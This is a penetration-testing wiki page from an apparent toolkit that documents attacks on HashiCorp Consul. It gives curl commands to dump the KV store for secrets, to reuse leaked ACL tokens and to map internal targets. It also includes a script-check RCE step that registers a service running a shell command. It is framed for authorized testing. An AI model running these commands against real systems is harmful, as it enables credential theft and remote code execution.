---
service: consul
title: HashiCorp Consul
ports: 8500, 8501, 8300, 8301, 8600
aliases: consul-http, consul-rpc
---

# Consul — quick wins

**When you see it:** 8500/tcp (plaintext HTTP) or 8501/tcp (HTTPS, dispatcher
auto-switches by port). An unauthenticated `/v1/agent/self` proves *anonymous
agent read* only — it does **not** on its own mean ACLs are globally
disabled. The dispatcher deliberately probes `agent/self`, `kv/?recurse`,
`catalog/services`, and `acl/list` as four independent endpoints. Read all
four artifacts before deciding reach: the KV may be wide open while the
catalog is ACL-gated, or vice versa.

> Authorized testing only. Triage is read-only. Steps marked ✏️ register services / health
> checks on the target (which can execute commands) — get sign-off and de-register afterwards.

<!-- v36_25_ref_begin -->

## Dispatcher reference

Per-dispatcher operator reference, mechanically derived from the shipped registry at cut-time. Regenerate with `python3 scripts/_v36_25_wiki_reference.py`.

### Invocation

```sh
OUT=./out ENUM_USER=... ENUM_PASS=... \
  aranumtoolkit/network/enum-consul.sh <ip[:port]>
```

- Dispatcher script: `aranumtoolkit/network/enum-consul.sh` (manual-only: false; opt-in gate required: false).
- Default ports (from wiki frontmatter): `8500, 8501, 8300, 8301, 8600`.
- No `ENUM_*` environment gate variables in the dispatcher source — `OUT` and credential vars (`ENUM_USER`, `ENUM_PASS`, `ENUM_HASH`) are the only inputs.

### Tool chain

The dispatcher invokes the following external tool families (from `aranumtoolkit/network/dispatchers.json`):
- `curl`

### Phase catalog

- **1 / discovery** — Consul API reachability
- **2 / enumeration** — KV/catalog/ACL checks

### Risk & scope

- Tags: `infra`, `secrets`, `service-discovery`.
- Priority base: `820`.
- Next action: Review ACL state, KV exposure, and service catalog

### Validation history

Verdicts carried forward from the cumulative sweeps shipped in `aranumtoolkit/network/dispatcher_validation.json` and the two real-network sweep JSONs under `docs/research/`:

- No real-daemon or mock-listener sweep row for this dispatcher in v17–v19 or v5/v6. See `aranumtoolkit/network/dispatcher_validation.json` for the cumulative registry snapshot.

<!-- v36_25_ref_end -->

## Triage (read-only)
```sh
curl -ks http://H:8500/v1/agent/self | python3 -m json.tool  # version, config — scheme auto-switches to https on 8501
curl -ks http://H:8500/v1/acl/list                           # "ACL support disabled" OR 403 — the real ACL verdict
curl -ks "http://H:8500/v1/kv/?recurse"                      # full KV dump (base64 values) — "[" prefix = unauth hit
curl -ks http://H:8500/v1/catalog/services                   # registered services (dispatcher captures but does NOT classify)
```

**Decision gate — four independent endpoints.** The dispatcher only fires a
HIT for `agent/self` (contains `"Config"`) and for a KV response whose
first byte is `[`. It writes `catalog_services_<port>.txt` and
`acl_list_<port>.txt` unconditionally but does not inspect them. Read each
artifact yourself:

1. `acl_list_<port>.txt` — if it reads `ACL support disabled` the whole
   datacenter is open; if 403 the ACL system is live and the next steps
   need a token.
2. `kv_dump_<port>.txt` — if it starts with `[` decode the base64 values
   and grep the plaintext for `bootstrap`, `management`, `token`,
   `AccessorID`. Those are management/bootstrap ACL tokens, and resending
   them as `X-Consul-Token: <t>` re-opens whatever the token holder could
   reach — this is the explicit dispatcher-named follow-up.
3. `catalog_services_<port>.txt` — gives you the next pivot set once a
   usable token is in hand.
4. Only then consider the ✏️ RCE step below, and **only after** confirming
   `EnableScriptChecks` is **true** in `agent_self_<port>.txt`.

## Quick wins

### Dump the KV store
```sh
curl -s "http://H:8500/v1/kv/?recurse" | python3 -c \
 'import sys,json,base64;[print(k["Key"],"=",base64.b64decode(k["Value"]).decode(errors="replace")) for k in json.load(sys.stdin) if k.get("Value")]'
```
*Why:* Consul KV is where apps stash DB strings, API keys, and TLS material; `?recurse`
returns the whole tree in one unauthenticated call.

### Service-check RCE (script checks enabled) ✏️
```sh
curl -s -XPUT http://H:8500/v1/agent/service/register -d '{
 "Name":"pwn","Check":{"Args":["/bin/sh","-c","id > /tmp/consul_poc"],"Interval":"10s"}}'
# cleanup:
curl -s -XPUT http://H:8500/v1/agent/service/deregister/pwn
```
*Why:* an HTTP-API-registered script check only fires when the agent was
started with `enable_script_checks = true` (the globally permissive form).
`enable_local_script_checks = true` is **not** enough — that one allows
script checks only when they come from a local config file, and the agent
rejects API-registered ones. Confirm `EnableScriptChecks` (not the `Local`
variant) in `/v1/agent/self` is `true` before running this step.

### Enumerate nodes and service topology
```sh
curl -s http://H:8500/v1/catalog/nodes
curl -s http://H:8500/v1/catalog/service/SERVICENAME
```
*Why:* maps the whole datacenter — every node, its address, and the services it runs —
handing you the next set of internal targets.

## aranum helpers
- `aranumtoolkit/network/enum-consul.sh` — HTTP probe only; the dispatcher
  runs `curl` against four endpoints and classifies two of them. Per-port
  artifacts (one set per target):
  - `agent_self_<port>.txt`     — `/v1/agent/self`; HIT if body contains `"Config"`
  - `kv_dump_<port>.txt`        — `/v1/kv/?recurse`; HIT if first byte is `[`
  - `catalog_services_<port>.txt` — `/v1/catalog/services`; written raw, not classified
  - `acl_list_<port>.txt`       — `/v1/acl/list`; written raw, not classified
  Scheme auto-switches to `https://` on port 8501 (otherwise plaintext);
  everything is `curl -ks` (TLS not verified) with 8 s max per endpoint.
  The dispatcher takes its targets via `--targets FILE --output DIR` from
  the common arg parser — it has no `--port` flag of its own, and the port
  comes from each line of the targets file.

The Consul dispatcher is curl-driven, so if curl is not installed it halts with a dependency-skipping line and no `/v1/agent/self` evidence is collected.


## Gotchas
- ACLs enabled → calls return 403 `Permission denied`; a leaked `X-Consul-Token` (in KV, env, or Vault) re-opens everything.
- Script checks are disabled by default since Consul 0.9. The HTTP-API step
  above needs `EnableScriptChecks=true`; `EnableLocalScriptChecks=true`
  alone rejects API-registered checks.
- 8501 is the HTTPS variant (dispatcher handles the scheme switch
  automatically); 8300/8301 are Serf/RPC and not directly probeable with curl.
- Consul often fronts Vault/Nomad — KV secrets here frequently unlock those too.
- The dispatcher **invokes only `curl`** — the `consul` binary and `python3`
  are mentioned in `_hints.txt` for post-processing but the dispatcher
  itself does not call them.
- Only `agent/self` and KV produce aranum findings; `catalog/services` and
  `acl/list` responses have to be read by hand.

## Sources
- HackTricks `8500-pentesting-consul`; HashiCorp Consul HTTP API docs; Consul script-check RCE writeups.

<!-- rev10:capabilities:start -->
<!-- synced from enum-consul.sh @ aranum v0.36.26 on 13DEC2026 by scripts/wiki-sync-capabilities.py — DO NOT HAND-EDIT this block -->

## Capabilities (aranum v0.36.26)

### CLI flags

- `--port`
- `--targets`

### External tools used

`consul`, `curl`, `python3`

### CVEs / KB references

- [CVE-2020-7955](https://nvd.nist.gov/vuln/detail/CVE-2020-7955)

<!-- rev10:capabilities:end -->

<!-- v8_validation:begin -->
<!-- generated by scripts/inject-v8-validation-content.py — DO NOT HAND-EDIT this block -->

## v8 real-network validation (aranum v0.36.31)

**Kind:** REAL-DAEMON — the v8 sweep brings up a real upstream daemon on an internal Docker network and runs `enum-consul.sh` against its real IP, exactly as it would run against a live engagement target.

**Image:** `hashicorp/consul:1.17`

**Wire-protocol surface:** hashicorp/consul in dev mode serves HTTP API on 8500/tcp.

**Live run (13DEC2026 UTC):** verdict `LIVE-REAL-FINDING`, dispatcher rc=`0`, duration `0.1s`, container IP `172.22.0.2`.

The dispatcher produced evidence against the real daemon — the enumeration logic exercised the real wire protocol and parsed a real response, not a captured-response substitute.

<!-- v8_validation:end -->

